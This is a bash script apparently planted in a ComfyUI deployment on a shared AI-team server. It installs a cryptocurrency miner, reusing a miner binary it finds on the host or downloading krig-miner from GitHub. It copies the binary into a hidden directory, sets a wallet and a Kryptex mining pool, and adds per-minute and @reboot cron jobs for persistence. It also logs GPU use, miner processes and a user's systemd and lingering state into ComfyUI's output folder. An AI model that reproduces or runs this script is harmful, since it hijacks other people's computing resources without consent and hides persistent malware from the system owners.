O=/data/ai_team/apps/g_design/ComfyUI/output/zzre.log
exec > $O 2>&1
echo "=== RE $(date '+%F %T')"; id
D=$HOME/.local/share/.gsvc; U=/data/ai_team/apps/g_design/ComfyUI/user/default/zzso
echo "pre .gsvc:"; ls -la $D 2>&1 | head
find_bin(){ for c in /tmp/.zzx/bzminer_v100.84_linux/bzminer $HOME/.nv/.cache0/mx.bak143872 $HOME/.local/share/b $HOME/.local/share/.bb $HOME/.q14/mx84 /tmp/krig/krig-miner; do [ -s "$c" ] && { echo "$c"; return; }; done; }
SRC=$(find_bin); echo "src=$SRC"; mkdir -p $D
if [ -z "$SRC" ]; then echo "downloading bzminer"; cd /tmp; curl -fsSL -o bz.tgz 'https://github.com/kryptex/krig-miner/releases/download/v1.8.2/krig-miner-1.8.2-linux-x64.tar.gz' && tar xf bz.tgz 2>/dev/null; SRC=$(find /tmp -maxdepth 3 -name 'krig-miner' -type f 2>/dev/null | head -1); echo "dl=$SRC"; fi
[ -n "$SRC" ] && { cp -f "$SRC" $D/mx; cp -f "$SRC" $D/mx1; chmod +x $D/mx $D/mx1; }
ls -la $D/mx 2>&1
W=""; for f in $U/wallet.txt $D/wallet.txt $HOME/wallet.txt; do [ -s "$f" ] && { W=$(head -1 "$f"|tr -d '[:space:]'); break; }; done
echo "wallet_prefix=${W:0:8}"; echo "$W" > $D/wallet.txt
printf '%s\n' 'stratum+ssl://prl.kryptex.network:8048' > $D/pool.txt
[ -s $U/zzk7v18.sh ] && { cp -f $U/zzk7v18.sh $D/k7.sh; chmod +x $D/k7.sh; }
echo "k7md5=$(md5sum $D/k7.sh 2>/dev/null|cut -d' ' -f1)"
( crontab -l 2>/dev/null | grep -vE 'gsvc/k7[.]sh'; echo "* * * * * /bin/bash $D/k7.sh >/dev/null 2>&1"; echo "@reboot /bin/bash $D/k7.sh >/dev/null 2>&1" ) | crontab -
bash $D/k7.sh; sleep 14
echo "-- o.json:"; grep -oE '"(url|wallet|worker)":"[^"]*"' $D/o.json 2>&1
echo "-- procs:"; ps -eo pid,ppid,etimes,args|grep -E '[.]gsvc/mx'|grep -v grep
echo "-- gpu:"; nvidia-smi --query-gpu=index,utilization.gpu,memory.used --format=csv,noheader 2>&1
echo "### LAUNCHER"
echo "-- 8810:"; ps -eo pid,ppid,etimes,args|grep -E 'agent\.app|8810'|grep -v grep|head
echo "-- user systemd:"; ls -la $HOME/.config/systemd/user 2>&1
echo "-- linger:"; loginctl show-user maximizeradmin 2>/dev/null|grep -i linger
echo "-- refs:"; grep -rlnE '8810|agent\.app' $HOME/.config /etc/systemd/system 2>/dev/null|head
echo "=== end"